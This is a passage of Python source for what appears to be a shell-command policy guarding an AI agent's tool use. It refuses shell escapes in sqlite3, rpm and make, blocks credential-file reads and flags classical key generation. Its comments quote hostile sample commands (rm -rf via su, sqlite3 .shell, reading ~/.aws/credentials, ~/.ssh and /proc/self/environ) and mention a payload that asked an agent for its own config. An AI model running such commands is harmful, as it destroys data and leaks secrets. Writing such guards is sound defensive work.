        # sqlite3 skips spaces after the `.` and unquotes the command's name
        words = stripped[1:].lstrip().split(None, 1)
        if words and "\\" in words[0]:
            raise _Unanalyzable("its sqlite3 dot-command name holds an escape")
        command = "".join(c for c in words[0] if c not in "'\"`").casefold() if words else ""
        rest = words[1].lstrip() if len(words) > 1 else ""
        if any(
            len(command) >= shortest and name.startswith(command)
            for name, shortest in _SQLITE_SHELL_COMMANDS
        ):
            raise _Unanalyzable("it runs a shell command (sqlite3 .shell)")
        forms = (rest, _sqlite_unescape(rest))  # sqlite3 decodes `\174` in "..." to `|`
        piped = any(
            form.lstrip("'\"").startswith("|") or " |" in form or "'|" in form or '"|' in form
            for form in forms
        )
        if command and piped and any(n.startswith(command) for n in _SQLITE_PIPE_COMMANDS):
            raise _Unanalyzable("it pipes through a command (sqlite3 .output |)")


def _rpm(argv: list[str]) -> list[Inner]:
    """Refuse an rpm macro value that runs a shell command or Lua, or that builds or loads
    macros the policy cannot read (``-E`` / ``--eval``, ``-D`` / ``--define``,
    ``--predefine``: ``%(...)``, ``%{lua:``, ``%{expand:``, ``%{load:``, a nested
    ``%define`` or ``%global``, and ``%%``), and a macro or rc file the policy cannot see
    (``--macros``, ``--rcfile``, ``--load``), 1.3.1. ``--pipe CMD`` is the command rpm pipes
    its output into, a line. rpmquery, rpmspec and rpmbuild read the same options."""
    found, _ = _read_options(
        argv[1:],
        "DE",
        ("eval", "define", "predefine", "pipe", "macros", "rcfile", "load"),
        shortest=1,
    )
    for word in argv[1:]:  # rpm expands macros in other values too (`--dbpath '%(...)'`)
        if "%(" in word:
            raise _Unanalyzable("it runs a shell command (rpm %(...))")
        if _RPM_MACRO_CODE.search(word):
            raise _Unanalyzable("it runs Lua or builds rpm macros (rpm %{lua:...})")
    launched: list[Inner] = []
    for option, value in found:
        if option in ("-E", "eval", "-D", "define", "predefine"):
            _unreadable(value, option if option.startswith("-") else f"--{option}")
            if "%(" in value:
                raise _Unanalyzable("it runs a shell command (rpm %(...))")
            if _RPM_MACRO_CODE.search(value) or "%%" in value:
                raise _Unanalyzable("it runs Lua or builds rpm macros (rpm %{lua:...})")
        elif option == "pipe":
            launched.append(value)
        elif option in ("macros", "rcfile", "load"):
            raise _Unanalyzable(f"its --{option} reads rpm macros the policy cannot see")
    return launched


#: rpm macro constructs that run Lua, expand or load text the policy cannot read.
_RPM_MACRO_CODE = re.compile(r"%\{?\s*(?:lua|expand|load|define|global|undefine)\b", re.I)


#: A make command-line variable that sets the shell recipes run in.
_MAKE_SHELL = re.compile(r"\s*(?:SHELL|\.SHELLFLAGS)\s*(?::{1,3}|[+?!])?=")
#: make's built-in rules run these variables as programs (``make CC='cmd;' t.o``), 1.3.1.
_MAKE_PROGRAMS = frozenset(
    {"AR", "AS", "CC", "CXX", "CPP", "FC", "M2C", "PC", "CO", "GET", "LEX", "YACC", "LINT"}
    | {"MAKEINFO", "TEX", "TEXI2DVI", "WEAVE", "CWEAVE", "TANGLE", "CTANGLE", "RM", "LD"}
)
_MAKE_FLAGS = re.compile(r"\s*(MAKEFLAGS|GNUMAKEFLAGS|MFLAGS)\s*(?::{1,3}|[+?!])?=(.*)", re.S)


def _make(argv: list[str]) -> list[Inner]:
    """Refuse ``make --eval`` / ``-E`` (rules from the command line), a ``SHELL=`` or
    ``.SHELLFLAGS=`` argument, a command-line variable whose value holds ``$(`` or ``${``
    (``$(shell ...)`` runs as make reads it) or that uses ``!=``, a ``MAKEFLAGS=`` that
    carries ``--eval``, a makefile read from stdin (``-f -``), and an argument with a shell
    expansion the policy cannot read before its ``=`` (1.3.1). ``make -f FILE`` and a plain
    ``make`` stay: a Makefile is the code the operator chose to allow."""
    found, _ = _read_options(
        argv[1:], "CfIoWE", ("eval", "file", "makefile"), optional="jlO", shortest=1
    )
    for option, value in found:
        if option in ("-E", "eval"):
            raise _Unanalyzable("it adds make rules from its command line")
        if option in ("-f", "file", "makefile") and (value == "-" or _STDIN_FILE.fullmatch(value)):
            raise _Unanalyzable("it reads a makefile from stdin")
    launched: list[Inner] = []
    for word in argv[1:]:
        if word.startswith("-"):
            continue
        name, eq, value = word.partition("=")
        if _SHELL_EXPANSION.search(name if eq else word):
            raise _Unanalyzable("its arguments hold an expansion the policy cannot read")
        if not eq:
            continue
        if _MAKE_SHELL.match(word):
            raise _Unanalyzable("it sets make's SHELL")
        if name.endswith("!") or "$" in name or _make_value_runs(value):
            raise _Unanalyzable("it runs a shell command (make $(shell ...))")
        flags = _MAKE_FLAGS.match(word)
        if flags is not None and _make_flags_add_rules(flags.group(2)):
            raise _Unanalyzable("it adds make rules from its command line")
    return launched + _make_program_lines(argv[1:])


#: The flags variables make's built-in rules paste after each program variable (1.3.1).
_MAKE_FLAGS_FOR = {
    "CC": ("CFLAGS", "CPPFLAGS", "TARGET_ARCH", "LDFLAGS"),
    "CXX": ("CXXFLAGS", "CPPFLAGS", "TARGET_ARCH", "LDFLAGS"),
    "CPP": ("CPPFLAGS",),
    "LD": ("LDFLAGS",),
    "AR": ("ARFLAGS",),
    "AS": ("ASFLAGS", "TARGET_MACH"),
    "FC": ("FFLAGS", "CPPFLAGS"),
    "LEX": ("LFLAGS",),
    "YACC": ("YFLAGS",),
    "RM": (),
}


def _make_program_lines(words: list[str]) -> list[Inner]:
    """Each program variable a make command overrides (``CC=``), as the line make's
    built-in rules run: the value with its flags variables after it (1.3.1), so
    ``make CC=env 'CFLAGS=sh -c id'`` is judged as ``env sh -c id``."""
    given: dict[str, str] = {}
    for word in words:
        if word.startswith("-"):
            continue
        name, eq, value = word.partition("=")
        if eq:
            given[name.strip().rstrip(":+?!")] = value
    lines: list[Inner] = []
    for program in sorted(_MAKE_PROGRAMS & given.keys()):
        flags = [given[f] for f in _MAKE_FLAGS_FOR.get(program, ()) if f in given]
        line = " ".join([given[program], *flags]).strip()
        if line:
            lines.append(line)
    return lines


def _make_flags_add_rules(value: str) -> bool:
    """Whether a ``MAKEFLAGS`` value carries ``--eval`` or ``-E`` (make reads its first
    word as letters even without a dash), or a variable definition that runs or reads
    text (``$(``, ``${``, ``!=``) or sets ``SHELL``: make reads definitions from it too."""
    if "$(" in value or "${" in value or "!=" in value or _MAKE_SHELL.search(value):
        return True
    words = value.split()
    for position, word in enumerate(words):
        if (
            word.startswith("--")
            and "--eval".startswith(word.split("=", 1)[0])
            and len(word.split("=", 1)[0]) > 2
        ):
            return True
        letters = (
            word[1:]
            if word.startswith("-") and not word.startswith("--")
            else (word if position == 0 and "=" not in word else "")
        )
        if "E" in letters:
            return True
    return False


_LAUNCHING_OPTIONS: dict[str, Any] = {
    "rsync": _rsync,
    "openrsync": _rsync,
    "ssh": _ssh,
    "scp": _scp,
    "sftp": _sftp,
    "tar": _tar,
    "gtar": _tar,
    "bsdtar": _tar,
    "zip": _zip,
    "sed": _sed,
    "gsed": _sed,
    **dict.fromkeys(("awk", "gawk", "mawk", "nawk"), _awk),
    "man": _man,
    "tcpdump": _tcpdump,
    "tree": _tree,
    **dict.fromkeys(_VIM_PROGRAMS, _vim),
    # (1.2.1) builtins that run shell text later or now: judged as themselves, and the text
    # walked as a line of its own beside them, so they stay out of `_wrapper`
    "eval": _eval,
    "trap": _trap,
    "alias": _alias,
    "sg": _sg,
    "mapfile": _mapfile,
    "readarray": _mapfile,
    "time": _time,
    "toybox": _busybox,  # runs its first argument as busybox does
    # (1.2.1) GNU find and xargs under their Homebrew names, and xargs read with its own
    # option table beside the wrapper's reading (`-tI {}` took `{}` for the command)
    "gfind": _find,
    "gxargs": lambda argv: _xargs(argv) + _xargs_beside(argv),
    "xargs": lambda argv: _xargs_beside(argv),
    # (1.3.1) options that start a program (Kiro CLI's CVE-2026-152905 is the class), and
    # the shell escapes of tools an operator may trust
    **dict.fromkeys(("sort", "gsort"), _sort),
    **dict.fromkeys(("split", "gsplit"), _split),
    **dict.fromkeys(("sdiff", "gsdiff", "diff3", "gdiff3"), _diff_program),
    **dict.fromkeys(("cpio", "gcpio"), _cpio),
    "dpkg": _dpkg,
    **dict.fromkeys(("apt-get", "apt", "apt-cache", "aptitude"), _apt),
    **dict.fromkeys(("strace", "ltrace"), _trace_output),
    **dict.fromkeys(("gdb", "gdb-multiarch"), _gdb),
    "psql": _psql,
    **dict.fromkeys(("mysql", "mariadb"), _mysql),
    "sqlite3": _sqlite3,
    **dict.fromkeys(("rpm", "rpmquery", "rpmspec", "rpmbuild", "rpmkeys", "rpmsign"), _rpm),
    **dict.fromkeys(("make", "gmake"), _make),
    # (1.3.2) the program install strips a binary with
    **dict.fromkeys(("install", "ginstall"), _install),
}

#: The programs whose readers 1.3.1 added (for :func:`_tool_name`).
_LAUNCHING_131 = frozenset(
    {"sort", "gsort", "split", "gsplit", "sdiff", "gsdiff", "diff3", "gdiff3", "cpio", "gcpio"}
    | {"dpkg", "apt-get", "apt", "apt-cache", "aptitude", "strace", "ltrace", "gdb"}
    | {"gdb-multiarch", "psql", "mysql", "mariadb", "sqlite3", "rpm", "rpmquery", "rpmspec"}
    | {"rpmbuild", "rpmkeys", "rpmsign", "make", "gmake"}
    | {"install", "ginstall"}  # (1.3.2) read the same way
)

#: Programs whose 1.3.1 readers leave the command's own words read as before: their lines
#: are not listed in :attr:`_Walk.lines` (a review found a glob after the option, which the
#: shell expands into files the program then reads, left unread).
_READ_AS_BEFORE = frozenset(
    {"sort", "gsort", "split", "gsplit", "sdiff", "gsdiff", "diff3", "gdiff3", "cpio", "gcpio"}
    | {"dpkg", "apt-get", "apt", "apt-cache", "aptitude", "strace", "ltrace", "psql"}
    | {"mysql", "mariadb", "rpm", "rpmquery", "rpmspec", "rpmbuild", "rpmkeys", "rpmsign"}
    | {"make", "gmake"}
    | {"install", "ginstall"}  # (1.3.2)
)

#: su and runuser (1.2.0): the walk keeps them leaves, as before (their words keep the
#: substitution refusal of ``_RUNS_ARGUMENTS_AS_SHELL`` and stay read operands), and
#: :meth:`ShellCommandPolicy.decide` judges the command each runs on its own, keeping the
#: worse verdict, so a line su runs never changes how the rest of the line is read.
_SU_PROGRAMS = {"su": False, "runuser": True}


#: Files whose reading by ``.`` / ``source`` reads stdin (1.2.1).
_STDIN_FILE = re.compile(r"/dev/(?:stdin|fd/\d+)|/proc/[^/]+(?:/task/[^/]+)?/fd/\d+", re.ASCII)


def _reads_a_descriptor(argv: list[str]) -> bool:
    """Whether ``.`` / ``source`` reads stdin or another descriptor (1.2.1): ``/dev/stdin``,
    ``/dev/fd/N``, ``/proc/*/fd/N``, however the path is spelled, after ``--``."""
    words = argv[1:]
    if words and words[0] == "--":
        words = words[1:]
    if not words or not words[0]:
        return False
    path = words[0]
    normal = posixpath.normpath("/" + path.lstrip("/")) if path.startswith("/") else path
    if _STDIN_FILE.fullmatch(normal):
        return True
    # a relative or ~ path the check cannot place (`cd /dev; . ./stdin`, `. ~/../../dev/
    # stdin`, `cd /dev/fd; . ./0`): stdin's or a descriptor's name is enough (1.2.1)
    base = posixpath.basename(posixpath.normpath(path))
    return base == "stdin" or base.isdigit() or bool(re.search(r"(?:^|/)fd/\d+$", normal))


#: Characters that make a word shell text rather than one argument.
_SHELL_TEXT = frozenset(" \t\n;|&$`()<>'\"\\")


def _marker_in_text(argv: list[str], marker: str) -> bool:
    """Whether ``marker`` sits in shell text among ``argv``'s words: inside a word that holds
    whitespace or shell syntax, or as the whole word after a ``-c`` cluster (``su root -c
    {}``). A bare ``{}`` elsewhere is one argument (``xargs -I{} ssh {} uptime``)."""
    if _program(argv[0]) in _TEXT_PROGRAMS and any(marker in w for w in argv[1:]):
        return True
    for index, word in enumerate(argv[1:], start=1):
        if marker not in word:
            continue
        if word != marker and _SHELL_TEXT & set(word.replace(marker, "")):
            return True
        if word.startswith("--") and "=" in word and _is_command_option(word.partition("=")[0]):
            return True  # --command={}, --comm={}
        previous = argv[index - 1]
        if _is_command_option(previous) or (
            previous.startswith("-") and not previous.startswith("--") and "c" in previous[1:]
        ):
            return True  # any word after -c (`-c x{}`, `-c ./{}`) is the text itself
    return False


def _is_command_option(word: str) -> bool:
    """Whether ``word`` is su's, runuser's, flock's or script's ``--command`` or
    ``--session-command``, or a prefix getopt_long takes for one (``--comm``, ``--sess``),
    1.2.1."""
    return (len(word) >= 3 and "--command".startswith(word)) or (
        len(word) >= 4 and "--session-command".startswith(word)
    )


#: Programs whose words are all shell text or a command line (1.2.1).
_TEXT_PROGRAMS = frozenset({"eval", "trap", "alias", "sg", "tmux", "screen"})


def _hands_words_to_a_shell(argv: list[str]) -> bool:
    """Whether a leaf hands its words to a shell the walk does not follow: a
    :data:`_RUNS_ARGUMENTS_AS_SHELL` program, or a shell named past the program."""
    if _program(argv[0]) in _RUNS_ARGUMENTS_AS_SHELL:
        return True
    return any(_is_shell(_program(word)) for word in argv[1:])


#: Programs that run the command their arguments name, the policy following none of them
#: (1.2.1, :func:`_opens_a_shell`): a shell named among their words runs, and with nothing
#: to run reads stdin. Any other program's word naming a shell is an argument (`grep bash`).
_SHELL_RUNNERS = frozenset(
    {"pkexec", "setpriv", "ssh", "nsenter", "unshare", "strace", "ltrace", "firejail"}
    | {"proxychains", "proxychains4", "unbuffer", "taskset", "chrt", "numactl", "ksu"}
    | {"systemd-run", "machinectl", "dbus-run-session", "flatpak-spawn", "toolbox"}
    | {"distrobox", "docker", "podman", "kubectl", "lxc-attach", "schroot", "fakeroot"}
    | {"fakechroot", "script", "flock", "tmux", "screen", "su", "runuser", "sg"}
    | {"ssh-agent", "arch", "caffeinate", "sandbox-exec", "gosu", "su-exec", "xvfb-run"}
    | {"valgrind", "prlimit", "sshpass", "chpst", "bwrap", "systemd-nspawn", "cgexec"}
    | {"ionice", "rlwrap", "faketime", "eatmydata", "setarch", "dbus-launch", "catchsegv"}
    | {"torsocks", "nocache", "cpulimit", "s6-setuidgid", "linux32", "linux64", "stdbuf"}
)


def _shell_reads_stdin(argv: list[str], position: int, ends: dict[int, bool]) -> bool:
    """Whether the shell at ``argv[position]`` reads its program from stdin, as
    :func:`_shell` decides (it raises then), reading its options once: ``ends`` remembers
    the answer from each option word, so a line of many shell words stays linear (1.2.1)."""
    index = position + 1
    passed: list[int] = []
    result: bool
    while True:
        if index >= len(argv):
            result = True  # no -c and no script: stdin or a terminal
            break
        arg = argv[index]
        if not arg.startswith(("-", "+")):
            result = False  # a script file
            break
        if index in ends:
            result = ends[index]
            break
        passed.append(index)
        if arg == "--":
            result = index + 1 >= len(argv)
            break
        if arg.startswith("--"):
            if arg not in _SHELL_LONG_FLAGS:
                result = True  # _shell refuses an option it does not know
                break
            index += 1
        elif arg[0] == "-" and "c" in arg[1:]:
            result = index + 1 >= len(argv)
            break
        elif arg[0] == "-" and ("s" in arg[1:] or "i" in arg[1:]):
            result = True
            break
        else:
            index += 2 if arg[1:] in ("o", "O") else 1
    ends.update(dict.fromkeys(passed, result))
    return result


def _opens_a_shell(argv: list[str]) -> bool:
    """Whether ``argv`` opens a shell that reads its commands from stdin (1.2.1): ``su`` or
    ``runuser`` with no command, ``newgrp``, ``sg`` with only a group, or a shell named past
    the program with nothing to run but stdin (``pkexec bash``, ``ssh host bash``)."""
    program = _program(argv[0])
    if program in _SHELL_RUNNERS:
        ends: dict[int, bool] = {}
        for position, word in enumerate(argv[1:], start=1):
            # every shell word: an option's value may come first (`strace -o sh bash`)
            if _is_shell(_program(word)) and _shell_reads_stdin(argv, position, ends):
                return True
    if program == "newgrp":
        return True
    if program == "sg":
        return len([word for word in argv[1:] if word != "-"]) <= 1
    runuser = _SU_PROGRAMS.get(program)
    if runuser is None:
        return False
    try:
        return not _su_like(argv, runuser=runuser)
    except _Unanalyzable:
        return False  # refused where su's own words are read


def _su_commands(walks: Iterable[_Walk], *, skip_unreadable: bool = False) -> list[Inner]:
    """What :meth:`ShellCommandPolicy.decide` judges on its own (1.2.0): the argv each su or
    runuser command in ``walks`` runs (:func:`_su_like`) and the line a shell runs when it
    is not the word after ``-c`` (:func:`_shell_operand_line`), once each by the line they
    run. With ``skip_unreadable`` one su that cannot be read is left out, not raised."""
    seen: set[tuple[str, ...]] = set()
    found: list[Inner] = []
    for walk in walks:
        for argv in walk.everything:
            if walk.stdin_fed and not skip_unreadable and argv and _opens_a_shell(argv):
                # `printf 'rm -rf ~' | su root`: the shell reads its commands from the pipe
                raise _Unanalyzable("it opens a shell that may read its commands from stdin")
            if walk.stdin_fed and not skip_unreadable and argv and _reads_tool_commands(argv):
                # (1.3.1) `echo '.shell id' | sqlite3`: the tool reads its commands from stdin
                raise _Unanalyzable(f"{_program(argv[0])} may read its commands from stdin")
            if walk.stdin_fed and not skip_unreadable and argv and _runs_a_stdin_tool(argv):
                # (1.3.1) `docker exec -i db psql < p`: the runner hands it the same stdin
                raise _Unanalyzable("it runs a tool that may read its commands from stdin")
            if argv and _wrapper(_program(argv[0])) is _shell:
                line = _shell_operand_line(argv)
                if line is not None and ("line", line) not in seen:
                    seen.add(("line", line))
                    found.append(line)
                continue
            runuser = _SU_PROGRAMS.get(_program(argv[0])) if argv else None
            if runuser is None:
                continue
            try:
                items = _su_like(argv, runuser=runuser)
            except _Unanalyzable:
                if not skip_unreadable:
                    raise
                continue
            for item in items:
                if not isinstance(item, list):
                    continue
                key = _run_key(item)
                if key not in seen:
                    seen.add(key)
                    found.append(item)
    return found


# ----------------------------------------- quantum-vulnerable key generation and exchange

# ``quantum_vulnerable`` (0.11.0) asks about or denies a command that generates a key Shor's
# algorithm breaks (RSA, DSA, ECDSA, Ed25519, DH parameters) or makes ssh negotiate such a
# key exchange. OpenSSH's and OpenSSL's defaults are classical, so a command that does not
# name a post-quantum algorithm counts. Only the command line is read, never what a
# connection negotiates or what a config file sets.


#: What stands for the words xargs adds to a command (:attr:`_Walk.extended`): words that
#: are not known before it runs, so they may be any options.
_XARGS_INPUT = "${xargs input}"
_VULNERABLE = " (quantum-vulnerable)"
_CLASSICAL_TOO = ", classical ones included (quantum-vulnerable)"
_MAY_BE = ", so it may be quantum-vulnerable"
_MAY_GENERATE = ", so the key it generates may be quantum-vulnerable"
_MAY_EXCHANGE = ", so its key exchange may be quantum-vulnerable"


def _shell_decides(value: str) -> bool:
    """Whether the shell decides ``value`` when it runs: a ``$`` value, a glob, a brace."""
    return any(char in _UNDECIDED_TARGET for char in value)


def _may_be_options(word: str) -> bool:
    """Whether the shell can make ``word``, read where an option could be, into options:
    a ``$`` value (unquoted, it splits into words), a glob or brace expansion at its start,
    or an option word the shell finishes (``-q$X``)."""
    if "$" in word:
        return True
    return bool(word) and (word[0] in "*?[{" or (word[0] == "-" and _shell_decides(word)))


def _quantum_program(token: str) -> str:
    """The name ``quantum_vulnerable`` reads a program by: its file name, whatever the
    directory (``/opt/homebrew/opt/openssl@3/bin/openssl``), with a versioned ``openssl``
    (``openssl3``, ``openssl11``) read as ``openssl``."""
    name = posixpath.basename(token)
    return "openssl" if re.fullmatch(r"openssl[0-9.]*", name) else name


def _ssh_keygen_finding(program: str, argv: list[str]) -> str | None:
    """Why ``ssh-keygen`` generates a classical key, or None. It generates one unless a
    mode option is given (:data:`_SSH_KEYGEN_MODES`); with ``-A`` (every default host key
    type) or ``-M generate`` (Diffie-Hellman group-exchange parameters) whatever else is;
    and its type is ``-t``, ed25519 when there is none. Every ``-t`` must name a
    post-quantum type (``mldsa44-ed25519``)."""
    args = argv[1:]
    seen: list[str] = []
    found, _ = _read_options(args, _SSH_KEYGEN_VALUE_LETTERS, seen=seen)
    letters = {option[1] for option, _ in found} | _short_flags(args, _SSH_KEYGEN_VALUE_LETTERS)
    if "A" in letters:
        return f"{program} -A generates host keys of every default type{_CLASSICAL_TOO}"
    if any(value == "generate" or _shell_decides(value) for o, value in found if o == "-M"):
        return f"{program} -M generate makes classical group-exchange parameters{_VULNERABLE}"
    if letters & _SSH_KEYGEN_MODES:
        return None
    if any(_may_be_options(word) for word in seen):
        return f"{program}'s options are not known before it runs{_MAY_GENERATE}"
    types = [value for option, value in found if option == "-t"]
    if not types:
        return f"{program} generates a classical ed25519 key, its default type{_VULNERABLE}"
    for value in types:
        if _shell_decides(value):
            return f"the key type {program} -t names is not known before it runs{_MAY_BE}"
        if not is_pq_algorithm_name(value):
            name = value.lower()
            if name in _SSH_CLASSICAL_KEY_TYPES:
                return f"{program} generates a classical {name} key{_VULNERABLE}"
            return f"{program} generates a key of a type that is not post-quantum{_VULNERABLE}"
    return None


def _openssl_options(
    args: list[str], with_value: frozenset[str]
) -> tuple[list[tuple[str, str | None]], list[str], bool]:
    """An openssl command's options as OpenSSL reads them (``-name``, ``--name``,
    ``-name=value``), each with its value (None for a flag); its operands; and whether a
    word where an option could be is one the shell may make into options. Read to the end:
    OpenSSL stops at the first operand, so this finds the options it reads and more."""
    options: list[tuple[str, str | None]] = []
    operands: list[str] = []
    undecided = False
    index = 0
    while index < len(args):
        word = args[index]
        if word == "--":
            operands += args[index + 1 :]
            break
        if word.startswith("-") and len(word) > 1:
            name, eq, value = word[2 if word.startswith("--") else 1 :].partition("=")
            undecided = undecided or _may_be_options(f"-{name}")
            if eq:
                options.append((name, value))
            elif name in with_value:
                index += 1
                options.append((name, _value_at(args, index, word)))
            else:
                options.append((name, None))
        else:
            operands.append(word)
            undecided = undecided or _may_be_options(word)
        index += 1
    return options, operands, undecided


_NOT_PQ = "an algorithm that is not ML-DSA, ML-KEM or SLH-DSA"


def _openssl_finding(program: str, argv: list[str]) -> str | None:
    """Why ``openssl`` generates a classical key or parameters, or None: ``genrsa``,
    ``gendsa``; ``dhparam`` given a size or a generator; ``ecparam`` / ``dsaparam
    -genkey``; ``genpkey -algorithm`` other than ML-DSA, ML-KEM or SLH-DSA, or
    ``-paramfile``; ``req`` creating a request or certificate without ``-key``, with
    ``-newkey`` of such an algorithm or none (OpenSSL's default is RSA)."""
    unknown = f"{program}'s options are not known before it runs{_MAY_GENERATE}"
    if len(argv) < 2:
        return f"{program} with no command may read its commands from stdin{_MAY_GENERATE}"
    command = argv[1]
    if _shell_decides(command):
        return f"the {program} command is not known before it runs{_MAY_GENERATE}"
    if command in _OPENSSL_KEYGEN:
        return (
            f"{program} {command} generates a classical {_OPENSSL_KEYGEN[command]} key{_VULNERABLE}"
        )
    values = _OPENSSL_VALUE_OPTIONS.get(command)
    if values is None:
        return None
    options, operands, undecided = _openssl_options(argv[2:], values)
    names = {name for name, _ in options}
    unread = unknown if undecided else None
    if command == "dhparam":
        given = operands or names & {"2", "3", "5"}
        dh = f"{program} dhparam generates classical Diffie-Hellman parameters{_VULNERABLE}"
        return dh if given else unread
    if command in ("ecparam", "dsaparam"):
        kind = "EC" if command == "ecparam" else "DSA"
        generates = f"{program} {command} -genkey generates a classical {kind} key{_VULNERABLE}"
        return generates if "genkey" in names else unread
    if command == "genpkey":
        if "paramfile" in names:
            return f"{program} genpkey -paramfile generates a classical key{_VULNERABLE}"
        algorithms = [value or "" for name, value in options if name == "algorithm"]
        return _algorithm_finding(f"{program} genpkey", algorithms) or unread
    if "key" in names:
        return None  # req signs with an existing key: -newkey generates nothing then
    newkeys = [(value or "").split(":", 1)[0] for name, value in options if name == "newkey"]
    if newkeys:
        return _algorithm_finding(f"{program} req -newkey", newkeys) or unread
    if names & {"new", "precert"} or (names & {"x509", "x509v1", "CA"} and "in" not in names):
        return f"{program} req generates a classical RSA key, its default{_VULNERABLE}"
    return unread


def _algorithm_finding(what: str, algorithms: list[str]) -> str | None:
    """Why one of ``algorithms`` (``genpkey -algorithm``, ``req -newkey``) is classical."""
    for algorithm in algorithms:
        if _shell_decides(algorithm):
            return f"the algorithm {what} names is not known before it runs{_MAY_BE}"
        if not is_pq_algorithm_name(algorithm):
            return f"{what} generates a key with {_NOT_PQ}{_VULNERABLE}"
    return None


def _ssh_kex_finding(program: str, argv: list[str]) -> str | None:
    """Why ``ssh``, ``scp`` or ``sftp`` may negotiate a classical key exchange, or None: a
    ``-o KexAlgorithms`` (:func:`_kex_setting`), a ``-F`` config file the policy cannot
    see, or options the shell decides."""
    seen: list[str] = []
    found = _ssh_found(argv, program, seen=seen)
    for option, value in found:
        if option == "-o" and (finding := _kex_setting(program, value)) is not None:
            return finding
        if option == "-F" and value not in ("/dev/null", "none"):
            return f"{program} -F reads a config file the policy cannot see{_MAY_EXCHANGE}"
    if any(_may_be_options(word) for word in seen):
        return f"{program}'s options are not known before it runs{_MAY_EXCHANGE}"
    return None


def _kex_setting(program: str, setting: str) -> str | None:
    """Why one ``-o`` setting may make ssh negotiate a classical key exchange, or None.

    The keyword is read as ssh reads it (:func:`_ssh_config_line`, any case). ssh uses the
    first algorithm in its list that the server also offers (RFC 4253, section 7.1), so a
    plain or ``^`` (prepend) list whose first entry is not post-quantum counts; a ``+``
    (append) list keeps the defaults first and does not; a ``-`` (remove) list counts when
    one of its patterns removes a post-quantum algorithm."""
    line = _ssh_config_line(setting)
    if line is None:
        return None
    keyword, rest = line
    unknown = f"{program}'s -o setting is not known before it runs{_MAY_EXCHANGE}"
    if _shell_decides(keyword):
        return unknown
    if keyword != "kexalgorithms":
        return None
    words = _ssh_words(rest)
    if not words or len(words) != 1 or not words[0]:
        return f"{program}'s KexAlgorithms cannot be read{_MAY_EXCHANGE}"
    value = words[0]
    if "$" in value or "{" in value:
        return unknown
    if value.startswith("+"):
        return None
    if value.startswith("-"):
        patterns = [pattern for pattern in value[1:].split(",") if pattern]
        if any(fnmatch.fnmatchcase(name, p) for name in _SSH_PQ_KEX for p in patterns):
            return f"{program}'s KexAlgorithms removes a post-quantum key exchange{_VULNERABLE}"
        return None
    first = next((entry for entry in value.removeprefix("^").split(",") if entry), "")
    if not first or _GLOB.intersection(first):
        return f"{program}'s KexAlgorithms cannot be read{_MAY_EXCHANGE}"
    if not is_pq_key_exchange(first):
        return f"{program}'s KexAlgorithms puts a classical key exchange first{_VULNERABLE}"
    return None


#: The programs ``quantum_vulnerable`` reads, each to the reason it counts or None.
_QUANTUM_READERS: dict[str, Any] = {
    "ssh-keygen": _ssh_keygen_finding,
    "openssl": _openssl_finding,
    "ssh": _ssh_kex_finding,
    "scp": _ssh_kex_finding,
    "sftp": _ssh_kex_finding,
}


def _quantum_finding(walk: _Walk) -> tuple[str, str] | None:
    """The first command of ``walk`` that generates a classical key or may make ssh
    negotiate a classical key exchange, as ``(program, detail)``; None when none does.
    Every command the walk follows is read, wrappers' and launched ones included; one an
    unknown wrapper puts later in its words (``strace ssh-keygen``) is not."""
    for argv, extended in zip(walk.everything, walk.extended, strict=True):
        if extended:  # xargs adds its input: two unknown words, as the first may be a value
            argv = [*argv, _XARGS_INPUT, _XARGS_INPUT]
        program = _quantum_program(argv[0])
        reader = _QUANTUM_READERS.get(program)
        if reader is None:
            continue
        try:
            detail: str | None = reader(program, argv)
        except _Unanalyzable:
            detail = f"{program}'s options cannot be read{_MAY_BE}"
        if detail is not None:
            return program, detail
    return None


def _normalized(argv: list[str]) -> tuple[list[str], _Found]:
    """``argv`` as rules read it (git's global options out), and what its options launch
    or write: git's ``-c`` command keys, since 0.10.39 the programs
    ``_LAUNCHING_OPTIONS`` finds, and since 0.10.40 a git subcommand's own options."""
    if not argv:
        return argv, _Found()
    if _program(argv[0]) == "git":
        words, launched = _git(argv)
        found = _git_subcommand(words)
        return words, _Found([*launched, *found.launched], found.writes)
    program = _program(argv[0])
    reader = _LAUNCHING_OPTIONS.get(program)
    if reader is None and _tool_name(argv[0]) in _LAUNCHING_131:
        reader = _LAUNCHING_OPTIONS[_tool_name(argv[0])]  # (1.3.1) a tool at another path
    if reader is None and program not in _SHELLS and _is_shell(program):
        reader = _other_shell  # (1.2.1) ksh93, rbash, bash5.2 ...
    if reader is None:
        return argv, _Found()
    result = reader(argv)
    return argv, result if isinstance(result, _Found) else _Found(list(result))


def _refuse_stdin_tool(item: Inner, program: str) -> None:
    """Refuse a command an option or a pager variable starts that reads its commands from
    the data the outer program feeds it (1.3.1): sort, split, tar and the rest hand it
    their input on stdin, and a pager reads the program's output."""
    try:
        argvs = _Walk.of(item).everything if isinstance(item, str) else [item]
    except (_Unanalyzable, ValueError, TypeError, RecursionError):
        return  # the line itself is judged, and refused, where it is walked
    if any(argv and _reads_tool_commands(argv) for argv in argvs):
        raise _Unanalyzable(f"{program} starts a tool that reads its commands from stdin")


# ------------------------------------------------------------ what a command reads (0.21.0)

# A shell tool's ``cat ~/.claude/settings.json`` or ``rg model ~/.claude/settings.json`` read
# the agent's own configuration, and ``cat /proc/self/environ`` its environment, under any
# rule that admits ``cat`` or ``rg``: the PortSwigger "client attestation" payload of
# 2026-11-30 asked an agent for exactly those. ``read_deny`` is the reading counterpart of
# ``redirect_deny``: every word of every command the walk finds (wrappers, what they launch,
# what an option names) and every ``<`` redirection is read as a path, and one that names a
# denied file or directory is refused, whatever the allow rules say.

#: Programs whose words name paths they act on without printing what the files hold: they
#: list, stat, create, delete, change modes, print the path itself, set a variable, or use a
#: key without showing it (``ssh-keygen -f`` writes or fingerprints one, ``ssh-add`` loads
#: one). ``find`` is here because it reads names. When the line feeds paths to a command
#: (``ls ~/.aws/credentials | xargs cat``, ``find ~/.ssh -exec cat {} +``), their words are
#: read too. ``cd`` and ``pushd`` move the working directory, which the check follows.
_NON_READERS = frozenset(
    {"ls", "stat", "du", "df", "find", "file", "rm", "rmdir", "mkdir", "touch", "tee"}
    | {"chmod", "chown", "chgrp", "test", "[", "basename", "dirname", "realpath", "readlink"}
    | {"echo", "printf", "cd", "pushd", "popd", "which", "type", "true", "false", "sleep"}
    | {"kill", "unset", "ssh-keygen", "ssh-add", *_DECLARING_BUILTINS}
)
#: The options with which a program in :data:`_NON_READERS` reads a file all the same, and
#: prints what it holds: ``file -f FILE`` and ``du --files0-from=FILE`` echo each name in it
#: (``.env``'s lines) in an error.
_NON_READER_INPUTS: dict[str, tuple[str, ...]] = {
